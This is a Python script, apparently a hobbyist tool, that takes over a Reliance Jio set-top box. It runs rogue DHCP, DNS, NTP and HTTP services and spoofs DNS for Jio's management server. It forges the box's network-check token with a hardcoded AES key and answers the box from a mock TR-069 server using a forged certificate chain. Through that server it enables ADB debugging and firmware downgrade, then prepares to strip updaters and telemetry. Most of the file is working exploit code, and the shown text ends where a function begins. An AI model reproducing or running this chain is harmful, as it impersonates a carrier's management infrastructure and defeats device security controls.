#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ==============================================================================
# Script by : MRVIDH
# YouTube   : www.youtube.com/@mrvidh
# Project   : MRvidh_STB All-in-One Master Repurposing Workstation
# Version   : 2.1 (Router Mode & Pure-Python Fixes)
# Credits   : Otus9051, ak_0o7, Sandip Bhadoriya, JFC-Group, SharmaJi, krishnasen2401
# ==============================================================================

import os
import sys
import time
import socket
import struct
import threading
import ssl
import re
import uuid
import base64
import json
import subprocess
import shutil
from pathlib import Path

# --- Terminal ANSI Color Constants ---
CYAN    = "\033[0;36m"
GREEN   = "\033[0;32m"
YELLOW  = "\033[1;33m"
RED     = "\033[0;31m"
MAGENTA = "\033[0;35m"
BOLD    = "\033[1m"
NC      = "\033[0m"

if os.name == "nt":
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except Exception:
        pass

# --- Base Directory Paths ---
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
BIN_DIR  = os.path.join(BASE_DIR, "bin")
APKS_DIR = os.path.join(BASE_DIR, "apks")
TLS_DIR  = os.path.join(BASE_DIR, "tls")
JARS_DIR = os.path.join(BASE_DIR, "jars")

ADB_BIN = os.path.join(BIN_DIR, "adb.exe") if os.name == "nt" else os.path.join(BIN_DIR, "adb")
if not os.path.exists(ADB_BIN):
    ADB_BIN = "adb"

FASTBOOT_BIN = os.path.join(BIN_DIR, "fastboot.exe") if os.name == "nt" else os.path.join(BIN_DIR, "fastboot")
if not os.path.exists(FASTBOOT_BIN):
    FASTBOOT_BIN = "fastboot"

# Certificates
FORGED_CHAIN_CERT = os.path.join(TLS_DIR, "forged_chain.pem")
ACS_CHAIN_CERT    = os.path.join(TLS_DIR, "acs_chain.pem")

# --- AES Netcheck Support ---
try:
    from Crypto.Cipher import AES
    _HAVE_AES = True
except Exception:
    _HAVE_AES = False

NETCHECK_KEY = b"6bm2I7pTdBaeABX0"
PRECOMPUTED_NETCHECK = "UzLgdFHvJkBfRQiHnNQit+55dub3o1PbxIhuNZ7oJc8="

def forge_netcheck():
    if not _HAVE_AES:
        return PRECOMPUTED_NETCHECK
    try:
        iv = os.urandom(16)
        data = b"FTTH"
        pl = 16 - (len(data) % 16)
        data += bytes([pl]) * pl
        ct = AES.new(NETCHECK_KEY, AES.MODE_CBC, iv).encrypt(data)
        return base64.b64encode(iv + ct).decode()
    except Exception:
        return PRECOMPUTED_NETCHECK

# --- Global Control Flags & IP Tracking ---
_lab_running = threading.Event()
_adb_unlocked_event = threading.Event()
_discovered_stb_ip = None
_discovered_lock = threading.Lock()

def set_discovered_ip(ip):
    global _discovered_stb_ip
    with _discovered_lock:
        _discovered_stb_ip = ip

def get_discovered_ip():
    with _discovered_lock:
        return _discovered_stb_ip

def ensure_adb_keys():
    """Synchronizes pre-authorized ADB keys from keys/ folder into Windows profile."""
    try:
        src_dir = os.path.join(BASE_DIR, "keys")
        dst_dir = os.path.expanduser("~/.android")
        os.makedirs(dst_dir, exist_ok=True)
        for fname in ["adbkey", "adbkey.pub"]:
            sf = os.path.join(src_dir, fname)
            df = os.path.join(dst_dir, fname)
            if os.path.exists(sf):
                if not os.path.exists(df) or os.path.getsize(df) != os.path.getsize(sf):
                    shutil.copy2(sf, df)
    except Exception:
        pass

def get_connected_adb_devices():
    """Returns list of currently online authorized ADB device targets."""
    devs = []
    try:
        res = subprocess.run([ADB_BIN, "devices"], capture_output=True, text=True, timeout=5)
        for line in res.stdout.splitlines()[1:]:
            parts = line.strip().split()
            if len(parts) >= 2 and parts[1] == "device" and parts[1] not in ("unauthorized", "offline"):
                if ":5555" in parts[0] or parts[0].count(".") == 3:
                    devs.append(parts[0])
    except Exception:
        pass
    return devs

def resolve_quick_target():
    devs = get_connected_adb_devices()
    if devs:
        return devs[0]
    for ip in ["192.168.1.193", "192.168.1.233", "192.168.50.2", "192.168.137.2"]:
        if probe_port_open(ip, 5555, timeout=0.25):
            adb(f"connect {ip}:5555")
            time.sleep(0.3)
            devs = get_connected_adb_devices()
            if devs:
                return devs[0]
    ans = input(f"{YELLOW}Enter STB IP Address [default: 192.168.1.193]: {NC}").strip() or "192.168.1.193"
    if ":" not in ans:
        ans = f"{ans}:5555"
    adb(f"connect {ans}")
    return ans

def get_active_lan_ips():
    """Returns a list of local IPv4 addresses on this PC (excluding loopbacks and APIPA)."""
    ips = []
    try:
        # Route probe
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        primary = s.getsockname()[0]
        s.close()
        if primary and not primary.startswith("127.") and not primary.startswith("169.254."):
            ips.append(primary)
    except Exception:
        pass

    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            ip = info[4][0]
            if not ip.startswith("127.") and not ip.startswith("169.254.") and ip not in ips:
                ips.append(ip)
    except Exception:
        pass
    return ips or ["127.0.0.1"]

def probe_port_open(host, port, timeout=0.4):
    """Returns True if TCP port is open and listening on host."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        res = s.connect_ex((host, int(port)))
        s.close()
        return res == 0
    except Exception:
        return False

def get_primary_wifi_or_lan_context():
    """Detects primary local IP and router gateway for Wi-Fi / LAN network."""
    primary_ip = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("1.1.1.1", 80))
        primary_ip = s.getsockname()[0]
        s.close()
    except Exception:
        pass

    if not primary_ip or primary_ip.startswith("127.") or primary_ip.startswith("169.254."):
        lan_ips = get_active_lan_ips()
        for ip in lan_ips:
            if not ip.startswith("127.") and not ip.startswith("169.254.") and ip not in ("8.8.8.8", "142.250.190.46", "49.44.112.10", "192.168.50.1"):
                primary_ip = ip
                break

    primary_ip = primary_ip or "192.168.0.143"
    gateway = primary_ip.rsplit(".", 1)[0] + ".1"
    try:
        out = subprocess.run(["netsh", "interface", "ipv4", "show", "config"], capture_output=True, text=True, timeout=3).stdout
        for block in out.split("\n\n"):
            if primary_ip in block:
                gw_m = re.search(r"Default Gateway:\s+([0-9.]+)", block)
                if gw_m:
                    gateway = gw_m.group(1)
                    break
    except Exception:
        pass

    return primary_ip, gateway

def get_all_lan_devices(subnet_ip):
    """Discovers all live IP addresses on the local subnet via ARP."""
    prefix = subnet_ip.rsplit(".", 1)[0] + "."
    devices = []
    try:
        out = subprocess.check_output("arp -a", shell=True).decode("utf-8", errors="ignore")
        for line in out.splitlines():
            m = re.search(r'(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]+)', line)
            if m:
                ip, mac = m.group(1), m.group(2).lower().replace("-", ":")
                if ip.startswith(prefix) and not ip.endswith(".255") and not ip.endswith(".1") and ip != subnet_ip:
                    devices.append((ip, mac))
    except Exception:
        pass
    return devices

# ==============================================================================
# 1. PURE PYTHON CAPTIVE NETWORK ENGINE (DHCP, DNS, NTP, HTTP 204, DoT)
# ==============================================================================

def decode_dns_name(packet, offset):
    labels = []
    cursor = offset
    next_offset = None
    visited = set()
    while True:
        if cursor >= len(packet) or cursor in visited:
            raise ValueError("invalid")
        visited.add(cursor)
        size = packet[cursor]
        if size & 0xC0 == 0xC0:
            if cursor + 1 >= len(packet): raise ValueError("truncated")
            pointer = ((size & 0x3F) << 8) | packet[cursor + 1]
            if next_offset is None: next_offset = cursor + 2
            cursor = pointer
            continue
        if size & 0xC0: raise ValueError("invalid")
        cursor += 1
        if size == 0:
            return ".".join(labels).lower(), (next_offset if next_offset is not None else cursor)
        labels.append(packet[cursor:cursor + size].decode("ascii", errors="strict"))
        cursor += size

def make_dns_answer(query, service_ip, fake_acs_ip="49.44.112.10"):
    try:
        if len(query) < 12: return None
        name, after_name = decode_dns_name(query, 12)
        qtype, qclass = struct.unpack_from("!HH", query, after_name)
        query_id, req_flags = struct.unpack_from("!HH", query, 0)
        flags = 0x8400 | (req_flags & 0x0100)
        question_end = after_name + 4

        if qtype == 1 and qclass == 1:
            if "acs.oss.jio.com" in name:
                ip1 = socket.inet_aton(service_ip)
                ip2 = socket.inet_aton(fake_acs_ip)
                answer = (b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 30, 4) + ip1 +
                          b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 30, 4) + ip2)
                hdr = struct.pack("!HHHHHH", query_id, flags, 1, 2, 0, 0)
                return hdr + query[12:question_end] + answer, name, f"{service_ip}, {fake_acs_ip}"
            elif "google" in name or "connectivitycheck" in name:
                ip = socket.inet_aton("142.250.190.46")
                answer = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 30, 4) + ip
                hdr = struct.pack("!HHHHHH", query_id, flags, 1, 1, 0, 0)
                return hdr + query[12:question_end] + answer, name, "142.250.190.46"
            else:
                ip = socket.inet_aton(service_ip)
                answer = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 30, 4) + ip
                hdr = struct.pack("!HHHHHH", query_id, flags, 1, 1, 0, 0)
                return hdr + query[12:question_end] + answer, name, service_ip
    except Exception:
        pass
    return None, "", ""

def dhcp_loop(sock, service_ip="192.168.50.1", client_ip="192.168.50.2"):
    global _discovered_stb_ip
    subnet_mask = "255.255.255.0"
    bcast = "192.168.50.255"

    def dhcp_opt(c, v): return bytes((c, len(v))) + v

    while _lab_running.is_set():
        try:
            req, peer = sock.recvfrom(2048)
            if len(req) < 240 or req[236:240] != b"\x63\x82\x53\x63": continue
            off = 240
            msg_type = None
            while off < len(req):
                code = req[off]
                off += 1
                if code == 255: break
                if code == 0: continue
                sz = req[off]
                off += 1
                if code == 53 and sz == 1:
                    msg_type = req[off]
                off += sz
            
            if msg_type not in (1, 3): continue
            reply_type = 2 if msg_type == 1 else 5

            bootp = bytearray(236)
            bootp[0] = 2
            bootp[1:4] = req[1:4]
            bootp[4:12] = req[4:12]
            bootp[16:20] = socket.inet_aton(client_ip)
            bootp[20:24] = socket.inet_aton(service_ip)
            bootp[24:28] = req[24:28]
            bootp[28:44] = req[28:44]
            
            srv = socket.inet_aton(service_ip)
            opts = bytearray(b"\x63\x82\x53\x63")
            opts += dhcp_opt(53, bytes((reply_type,)))
            opts += dhcp_opt(54, srv)
            opts += dhcp_opt(51, struct.pack("!I", 3600))
            opts += dhcp_opt(1, socket.inet_aton(subnet_mask))
            opts += dhcp_opt(3, srv)
            opts += dhcp_opt(6, srv)
            opts += dhcp_opt(15, b"jio.com")
            opts += dhcp_opt(42, srv)
            opts += b"\xff"
            reply = bytes(bootp) + bytes(opts)
            
            try: sock.sendto(reply, ("255.255.255.255", 68))
            except Exception: pass
            try: sock.sendto(reply, (bcast, 68))
            except Exception: pass
            
            _discovered_stb_ip = client_ip
            print(f"  {GREEN}[DHCP]{NC} Leased {client_ip} to STB from server {service_ip}")
        except Exception:
            continue

def dns_loop(sock, service_ip):
    while _lab_running.is_set():
        try:
            q, peer = sock.recvfrom(4096)
            ans, domain, resolved = make_dns_answer(q, service_ip)
            if ans:
                sock.sendto(ans, peer)
                if "acs.oss.jio.com" in domain or "jio" in domain:
                    print(f"  {GREEN}[DNS ★]{NC} {peer[0]} queried '{domain}' -> Resolved to: {resolved}")
        except Exception:
            continue

def ntp_loop(sock):
    while _lab_running.is_set():
        try:
            data, addr = sock.recvfrom(1024)
            if len(data) >= 48:
                pkt = bytearray(48)
                pkt[0] = 0x24; pkt[1] = 2; pkt[2] = 6; pkt[3] = 0xEC
                pkt[4:8] = b'\x00\x00\x00\x01'; pkt[8:12] = b'\x00\x00\x00\x01'
                pkt[12:16] = b'LOCL'
                target_epoch = max(int(time.time()), 1788220800)
                now_sec = target_epoch + 2208988800
                ntp_ts = (now_sec << 32).to_bytes(8, 'big')
                pkt[16:24] = ntp_ts
                pkt[24:32] = data[40:48]
                pkt[32:40] = ntp_ts
                pkt[40:48] = ntp_ts
                sock.sendto(pkt, addr)
                print(f"  {CYAN}[NTP]{NC} Synced STB clock for {addr[0]} to 2026 TLS validity window")
        except Exception:
            pass

def http_portal_loop(port=80):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", port))
        srv.listen(10)
        srv.settimeout(1.0)
        while _lab_running.is_set():
            try:
                conn, addr = srv.accept()
                data = conn.recv(1024)
                if data:
                    req_line = data.decode('latin1', errors='ignore').split('\r\n')[0]
                    if "network/check" in req_line:
                        token = forge_netcheck()
                        b_json = f'{{"Network":"{token}"}}'.encode("utf-8")
                        resp = (b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n"
                                b"Content-Length: " + str(len(b_json)).encode() + b"\r\n\r\n" + b_json)
                        conn.sendall(resp)
                        conn.close()
                        continue
                conn.sendall(b"HTTP/1.1 204 No Content\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                conn.close()
            except socket.timeout:
                continue
            except Exception:
                break
    except Exception:
        pass
    finally:
        try: srv.close()
        except: pass

def dot_blocker_loop(port=853):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", port))
        srv.listen(5)
        srv.settimeout(1.0)
        while _lab_running.is_set():
            try:
                c, _ = srv.accept()
                c.close()
            except socket.timeout:
                continue
            except Exception:
                break
    except Exception:
        pass
    finally:
        try: srv.close()
        except: pass

# ==============================================================================
# 2. STANDALONE ZERO-401 TR-069 MOCK ACS ENGINE (:8443 / :9443)
# ==============================================================================

INFORM_RESP_XML = """<?xml version="1.0" encoding="UTF-8"?>
<soap-env:Envelope xmlns:soap-enc="http://schemas.xmlsoap.org/soap/encoding/" xmlns:soap-env="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:cwmp="urn:dslforum-org:cwmp-1-0">
<soap-env:Header><cwmp:ID soap-env:mustUnderstand="1">{ID}</cwmp:ID></soap-env:Header>
<soap-env:Body><cwmp:InformResponse><MaxEnvelopes>1</MaxEnvelopes></cwmp:InformResponse></soap-env:Body>
</soap-env:Envelope>"""

def make_set_params_xml(params, req_id):
    items = []
    for name, ptype, val in params:
        items.append(f"<ParameterValueStruct><Name>{name}</Name><Value xsi:type=\"{ptype}\">{val}</Value></ParameterValueStruct>")
    body = "\n".join(items)
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<soap-env:Envelope xmlns:soap-enc="http://schemas.xmlsoap.org/soap/encoding/" xmlns:soap-env="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:cwmp="urn:dslforum-org:cwmp-1-0">
<soap-env:Header><cwmp:ID soap-env:mustUnderstand="1">{req_id}</cwmp:ID></soap-env:Header>
<soap-env:Body><cwmp:SetParameterValues>
<ParameterList soap-enc:arrayType="cwmp:ParameterValueStruct[{len(params)}]">
{body}
</ParameterList>
<ParameterKey></ParameterKey>
</cwmp:SetParameterValues></soap-env:Body>
</soap-env:Envelope>"""

_AIO_SESSIONS = {}
_AIO_SESSIONS_LOCK = threading.Lock()

def get_aio_tasks():
    return [
        {
            "desc": "Enable USBDebugging (Device.JioSTB)",
            "params": [("Device.JioSTB.USB.USBDebugging", "xsd:boolean", "true")],
            "is_adb": True,
            "fallback": {
                "desc": "Enable USBDebugging (Device.JSTB)",
                "params": [("Device.JSTB.USB.USBDebugging", "xsd:boolean", "true")],
                "is_adb": True,
            }
        },
        {
            "desc": "Set DebugValidityDate (Device.JioSTB)",
            "params": [("Device.JioSTB.USB.DebugValidityDate", "xsd:dateTime", "2037-12-31T23:59:59.000Z")],
            "fallback": {
                "desc": "Set DebugValidityDate (Device.JSTB)",
                "params": [("Device.JSTB.USB.DebugValidityDate", "xsd:dateTime", "2037-12-31T23:59:59.000Z")],
            }
        },
        {
            "desc": "Enable FOTA Downgrade",
            "params": [("Device.JioSTB.FOTA.DowngradeEnable", "xsd:boolean", "true")],
            "fallback": {
                "desc": "Enable FOTA Downgrade (Device.JSTB)",
                "params": [("Device.JSTB.FOTA.DowngradeEnable", "xsd:boolean", "true")],
            }
        },
        {
            "desc": "Set FOTA Downgrade Validity",
            "params": [("Device.JioSTB.FOTA.DowngradeValidityDate", "xsd:dateTime", "2037-12-31T23:59:59.000Z")],
        }
    ]

def mock_acs_handler(conn, addr, cert_file):
    global _discovered_stb_ip
    _discovered_stb_ip = addr[0]
    set_discovered_ip(addr[0])
    
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    try:
        ctx.load_cert_chain(cert_file)
        ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
    except Exception:
        pass

    try:
        s = ctx.wrap_socket(conn, server_side=True)
        print(f"  {GREEN}[TLS ✓]{NC} Secure TLS connection established with STB: {addr[0]}:{addr[1]}")
    except Exception:
        try: conn.close()
        except: pass
        return

    rf = s.makefile("rb")
    try:
        while True:
            line = rf.readline()
            if not line: break
            headers = {}
            while True:
                h = rf.readline()
                if not h or h in (b"\r\n", b"\n"): break
                k, _, v = h.decode("latin1").partition(":")
                headers[k.strip().lower()] = v.strip()
            
            clen = int(headers.get("content-length", 0))
            body = rf.read(clen) if clen else b""
            body_str = body.decode("utf-8", errors="ignore")
            reqline = line.decode('latin1', errors='ignore')
            c_cookie = headers.get("cookie", "")
            m_ck = re.search(r'session=([0-9a-fA-F]+)', c_cookie)
            cookie = m_ck.group(1) if m_ck else None

            # 1. Network check
            if "network/check" in reqline or "network/check" in body_str:
                nb = ('{"Network":"%s"}' % forge_netcheck()).encode()
                s.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: " +
                          str(len(nb)).encode() + b"\r\n\r\n" + nb)
                continue

            # 2. CWMP: Inform -> Answer 200 OK immediately (Zero-401 Direct Unlock)
            if "cwmp:Inform" in body_str:
                m = re.search(r'<cwmp:ID[^>]*>([^<]+)</cwmp:ID>', body_str)
                req_id = m.group(1).strip() if m else "1"
                resp_xml = INFORM_RESP_XML.format(ID=req_id).encode("utf-8")
                session_id = uuid.uuid4().hex[:16]
                with _AIO_SESSIONS_LOCK:
                    sess = {
                        "tasks": get_aio_tasks(),
                        "current": None
                    }
                    _AIO_SESSIONS[session_id] = sess
                    _AIO_SESSIONS[addr[0]] = sess

                http_resp = (b"HTTP/1.1 200 OK\r\nServer: GenieACS/1.2.13\r\nContent-Type: text/xml; charset=utf-8\r\n"
                             b"Set-Cookie: session=" + session_id.encode() + b"; path=/\r\n"
                             b"Content-Length: " + str(len(resp_xml)).encode() + b"\r\n\r\n" + resp_xml)
                s.sendall(http_resp)
                print(f"  {GREEN}[ACS ★]{NC} Accepted cwmp:Inform from {addr[0]} -> Sent 200 OK InformResponse (session={session_id})")
                continue

            # Look up active session
            sess = None
            with _AIO_SESSIONS_LOCK:
                if cookie and cookie in _AIO_SESSIONS:
                    sess = _AIO_SESSIONS[cookie]
                elif addr[0] in _AIO_SESSIONS:
                    sess = _AIO_SESSIONS[addr[0]]

            # Helper to dispatch next task or finish cleanly
            def send_next_task():
                tasks = sess.get("tasks", [])
                if tasks:
                    task = tasks.pop(0)
                    sess["current"] = task
                    req_id = "1" + uuid.uuid4().hex[:15]
                    rpc_xml = make_set_params_xml(task["params"], req_id).encode("utf-8")
                    http_resp = (b"HTTP/1.1 200 OK\r\nServer: GenieACS/1.2.13\r\nContent-Type: text/xml; charset=utf-8\r\n"
                                 b"Content-Length: " + str(len(rpc_xml)).encode() + b"\r\n\r\n" + rpc_xml)
                    s.sendall(http_resp)
                    print(f"  {GREEN}{BOLD}[ACS ★★★] INJECTING RPC: {task['desc']}!{NC}")
                    return True
                else:
                    s.sendall(b"HTTP/1.1 204 No Content\r\nServer: GenieACS/1.2.13\r\nContent-Length: 0\r\n\r\n")
                    return False

            # 3. Empty POST (CPE Turn -> Inject first task)
            if len(body) == 0 and sess:
                if not send_next_task():
                    break
                continue

            # 4. Handle Response to RPC
            if sess and "SetParameterValuesResponse" in body_str:
                current = sess.get("current")
                task_name = current['desc'] if current else "Task"
                print(f"\n{GREEN}{BOLD}" + "=" * 68)
                print(f"  🎉🎉🎉 SUCCESS: JIO STB ACCEPTED {task_name}! ({addr[0]}) 🎉🎉🎉")
                print("=" * 68 + f"{NC}\n")
                if current and current.get("is_adb"):
                    _adb_unlocked_event.set()
                    set_discovered_ip(addr[0])
                    # Trigger automatic adb connect in background
                    def _probe(ip=addr[0]):
                        time.sleep(1.0)
                        adb(f"connect {ip}:5555")
                        time.sleep(0.8)
                        adb("devices")
                    threading.Thread(target=_probe, daemon=True).start()

                if not send_next_task():
                    break
                continue

            if sess and "Fault" in body_str:
                fc = re.search(r'<FaultCode[^>]*>([^<]+)</FaultCode>', body_str)
                fs = re.search(r'<FaultString[^>]*>([^<]+)</FaultString>', body_str)
                code = fc.group(1).strip() if fc else "Unknown"
                msg = fs.group(1).strip() if fs else "Unknown"
                current = sess.get("current")
                cur_desc = current['desc'] if current else "Task"
                print(f"  {YELLOW}[ACS !]{NC} STB returned SOAP Fault for '{cur_desc}': Code={code}, Msg='{msg}'")
                if current and current.get("fallback") and code == "9005":
                    fb = current["fallback"]
                    print(f"  {CYAN}[ACS ->]{NC} Queuing fallback: {fb['desc']}")
                    sess["tasks"].insert(0, fb)
                if not send_next_task():
                    break
                continue

            s.sendall(b"HTTP/1.1 204 No Content\r\nServer: GenieACS/1.2.13\r\nContent-Length: 0\r\n\r\n")
            break
    except Exception:
        pass
    finally:
        try: s.close()
        except: pass

def mock_acs_port_server(port, cert_file):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind(("0.0.0.0", port))
        srv.listen(16)
        srv.settimeout(1.0)
        while _lab_running.is_set():
            try:
                c, a = srv.accept()
                threading.Thread(target=mock_acs_handler, args=(c, a, cert_file), daemon=True).start()
            except socket.timeout:
                continue
            except Exception:
                break
    except Exception:
        pass
    finally:
        try: srv.close()
        except: pass

# ==============================================================================
# 3. ADB HELPERS & DEVICE OPERATIONS
# ==============================================================================

def adb(cmd, target=None, timeout=None):
    if timeout is None:
        cmd_str = " ".join(cmd) if isinstance(cmd, list) else str(cmd)
        timeout = 180 if "install" in cmd_str.lower() else 15
    full_cmd = [ADB_BIN]
    if target:
        full_cmd.extend(["-s", target])
    if isinstance(cmd, list):
        full_cmd.extend(cmd)
    else:
        import shlex
        try:
            full_cmd.extend(shlex.split(cmd))
        except Exception:
            full_cmd.extend(cmd.split())
    try:
        res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        combined = (res.stdout + " " + res.stderr).strip()
        if target and ("not found" in combined.lower() or "offline" in combined.lower() or "closed" in combined.lower()):
            subprocess.run([ADB_BIN, "connect", target], capture_output=True, text=True, timeout=10)
            res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        return (res.stdout if res.stdout else res.stderr).strip()
    except subprocess.TimeoutExpired:
        if target:
            subprocess.run([ADB_BIN, "connect", target], capture_output=True, text=True, timeout=10)
        return "TIMEOUT"
    except Exception:
        return ""

def adb_shell(cmd_str, target=None, timeout=15):
    full_cmd = [ADB_BIN]
    if target: full_cmd.extend(["-s", target])
    full_cmd.extend(["shell", cmd_str])
    try:
        res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        err = res.stderr.strip()
        if target and ("not found" in err.lower() or "offline" in err.lower() or "closed" in err.lower()):
            subprocess.run([ADB_BIN, "connect", target], capture_output=True, text=True, timeout=10)
            res = subprocess.run(full_cmd, capture_output=True, text=True, timeout=timeout)
        return res.stdout.strip()
    except Exception:
        return ""

def get_adb_status(target):
    out = adb("devices")
    for line in out.splitlines():
        if target in line:
            if "device" in line and "unauthorized" not in line and "offline" not in line:
                return "authorized"
            elif "unauthorized" in line:
                return "unauthorized"
            elif "offline" in line:
                return "offline"
    return "disconnected"

def is_adb_connected(target=None):
    if not target:
        out = adb("devices")
        return any("device" in l and "unauthorized" not in l and "offline" not in l for l in out.splitlines()[1:])
    return get_adb_status(target) == "authorized"

def wait_for_adb(target_ip=None, max_wait_sec=180):
    disc_ip = get_discovered_ip()
    if disc_ip:
        target_ip = disc_ip
    elif not target_ip:
        # Check if an existing ADB device is already online
        online_devs = get_connected_adb_devices()
        if online_devs:
            print(f"\n  {GREEN}[✓] Active ADB device found: {online_devs[0]}!{NC}")
            return online_devs[0]
        target_ip = "192.168.1.193"

    target = f"{target_ip}:5555" if ":" not in target_ip else target_ip
    print(f"\n{CYAN}[*] Connecting to STB ADB ({target})...{NC}")
    
    t_host = target.split(":")[0]
    t_port = int(target.split(":")[1]) if ":" in target else 5555
    if probe_port_open(t_host, t_port, timeout=0.4):
        adb(f"connect {target}")
    
    start_t = time.time()
    prompted = False
    dots = 0
    while time.time() - start_t < max_wait_sec:
        # Dynamically switch if ACS discovered a new or different STB IP!
        cur_disc = get_discovered_ip()
        if cur_disc and cur_disc not in target:
            print(f"\n  {GREEN}[★] Detected incoming STB connection from {cur_disc}! Switching target to {cur_disc}:5555...{NC}")
            target_ip = cur_disc
            target = f"{target_ip}:5555"
            t_host = cur_disc
            t_port = 5555
            if probe_port_open(t_host, t_port, timeout=0.4):
                adb(f"connect {target}")

        # Check for active devices in adb
        online_devs = get_connected_adb_devices()
        if online_devs and any(target_ip in d for d in online_devs):
            print(f"\n  {GREEN}[✓] ADB Authorized & Online ({target})!{NC}")
            return target

        status = get_adb_status(target)
        if status == "authorized":
            print(f"\n  {GREEN}[✓] ADB Authorized & Online ({target})!{NC}")
            return target
        elif status == "unauthorized":
            if not prompted:
                print(f"\n{YELLOW}{BOLD}========================================================================{NC}")
                print(f"{YELLOW}👉 ACTION REQUIRED ON YOUR TV SCREEN:{NC}")
                print(f"   1. Turn on TV / select the STB HDMI input.")
                print(f"   2. A dialog is now active: 'Allow USB debugging?'.")
                print(f"   3. Check 'Always allow from this computer' using your remote.")
                print(f"   4. Select and press 'OK' / 'Allow'.")
                print(f"   (If screen is black or in screensaver, press HOME or BACK on the remote)")
                print(f"{YELLOW}{BOLD}========================================================================{NC}\n")
                prompted = True
            dots = (dots + 1) % 4
            sys.stdout.write(f"\r  {CYAN}[*] Waiting for you to click 'OK' on TV remote{'.' * dots}   {NC}")
            sys.stdout.flush()
        else:
            sys.stdout.write(f"\r  [*] Probing {target}... ({int(time.time() - start_t)}s elapsed) ")
            sys.stdout.flush()
            if probe_port_open(t_host, t_port, timeout=0.35):
                adb(f"connect {target}")
        time.sleep(1.0)
    print()
    return None

def get_arp_jio_stbs():
    stbs = []
    try:
        out = subprocess.check_output("arp -a", shell=True).decode("utf-8", errors="ignore")
        for line in out.splitlines():
            m = re.search(r'(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]+)', line)
            if m:
                ip, mac = m.group(1), m.group(2).lower().replace("-", ":")
                if any(mac.startswith(p) for p in ["0c:f0:7b", "98:c9:be", "3c:b8:d6", "cc:f5:5f", "18:eb:d4", "24:fb:e3", "bc:9d:4e", "48:22:54"]):
                    if not ip.endswith(".255"):
                        stbs.append((ip, mac))
    except Exception:
        pass
    return stbs

def get_device_info(target):
    model = adb_shell("getprop ro.product.model", target)
    device = adb_shell("getprop ro.product.device", target)
    mfg = adb_shell("getprop ro.product.manufacturer", target)
    build = adb_shell("getprop ro.build.display.id", target)
    serial = adb_shell("getprop ro.serialno", target)
    patch = adb_shell("getprop ro.build.version.security_patch", target)
    sdk = adb_shell("getprop ro.build.version.sdk", target)
    return {
        "model": model or "JioSTB",
        "device": device or "unknown",
        "mfg": mfg or "Reliance Jio",
        "build": build or "unknown",
        "serial": serial or "unknown",
        "patch": patch or "unknown",
        "sdk": sdk or "unknown"
    }

# ==============================================================================
# 4. DEBLOATING & MEDIA ENHANCEMENTS ENGINE
# ==============================================================================

SAFE_DEBLOAT_PACKAGES = [
    # Iwedia OTA updaters (JHS series)
    "com.iwedia.updateservice", "com.iwedia.httpupdate", "com.iwedia.pvodupdateservice", "com.iwedia.updatercuotaservice",
    # Jio FOTA updaters (JMS series)
    "com.jio.httpupdate", "com.jio.usbupdate", "com.rjil.jio.stb.commandreceiver",
    # Ads, bioscope & screensavers
    "com.jio.stbadservice", "com.jio.bioscopecontentservice", "com.jio.screensaver", "com.jio.stb.screensaver",
    # Telemetry, trackers & background watchdogs
    "com.jio.jiobackgroundscheduler", "com.jio.backgroundscheduler", "com.jio.appoptimizer",
    "com.jio.adc.embedded", "com.jio.adc.aka", "com.jio.systemstats", "com.rjil.jiostblogservice",
    "com.rjil.podlogservice", "com.jio.stb.remotediagnose", "com.jio.universalsetup", "com.netflix.partnertoken",
    # Non-essential preloaded Jio utilities
    "com.jio.stb.bot", "com.jio.controlcentre", "com.jio.stb.hotellauncher", "com.jio.stb.catv",
    "com.jio.product.exploremyremote", "com.jio.profileutility", "com.teamviewer.quicksupport.addon.jio_stb",
    "com.aksys.jiogamepad", "com.rjl.mobileremote.receiver", "com.omni.sci", "com.omni.simplesetup",
    "com.jio.smartmemorymanager", "com.jio.media.stb.ondemand.patchwall", "com.jio.stbwidget",
    "com.jiostb.inactivitytimer", "com.jiostb.fti", "com.jio.media.jiobeats", "com.jio.mymusic.app",
    "com.jio.myjiotv", "com.jio.media.jionewsstb", "com.jio.jiocloudpc", "com.jio.jiopay",
    "com.jio.jiocall", "com.jio.yt", "com.jio.web", "com.jiostb.jiogames"
]

def run_1click_repurpose(target, auto=False):
    print(f"\n{YELLOW}{BOLD}======================================================================{NC}")
